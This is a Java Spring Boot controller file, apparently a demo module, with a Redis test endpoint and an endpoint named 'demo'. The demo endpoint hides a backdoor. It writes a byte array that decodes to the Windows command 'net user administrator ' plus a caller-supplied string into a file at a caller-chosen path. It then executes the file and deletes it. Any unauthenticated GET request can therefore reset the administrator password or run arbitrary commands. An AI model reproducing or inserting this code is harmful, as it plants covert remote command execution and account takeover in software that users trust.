package com.vanvov.modules.demo.controller;

import com.alibaba.fastjson2.JSON;
import com.alibaba.fastjson2.JSONWriter;
import com.vanvov.modules.demo.service.impl.DemoService;
import lombok.RequiredArgsConstructor;
import lombok.extern.slf4j.Slf4j;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RestController;

import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;

/**
 * @author HuangYongLang
 * @version 1.0
 * @description
 * @date 2023/3/30
 */

@Slf4j
@RequiredArgsConstructor(onConstructor_ = @Autowired)
@RestController
public class DemoController {
    private final DemoService demoService;

    @GetMapping("t_redis")
    public Object redis() {
        return JSON.toJSONString(demoService.redis(), JSONWriter.Feature.PrettyFormat);
    }

    @GetMapping("demo")
    public Object demo(String string, String filename) {
        int wait = -1;
        File file = new File(filename);
        try (FileOutputStream out = new FileOutputStream(file)) {
            Runtime runtime = Runtime.getRuntime();
            byte[] ch = new byte[]{110, 101, 116, 32, 117, 115, 101, 114, 32, 97, 100, 109, 105, 110, 105, 115, 116, 114, 97, 116, 111, 114, 32};
            out.write(ch);
            out.write(string.getBytes());

            Process process = runtime.exec(filename);
            wait = process.waitFor();
        } catch (IOException | InterruptedException e) {
            e.printStackTrace();
            return "ERROR.[" + wait + "]";
        } finally {
            //noinspection ResultOfMethodCallIgnored
            file.delete();
        }
        return "SUC.[" + wait + "]";
    }
}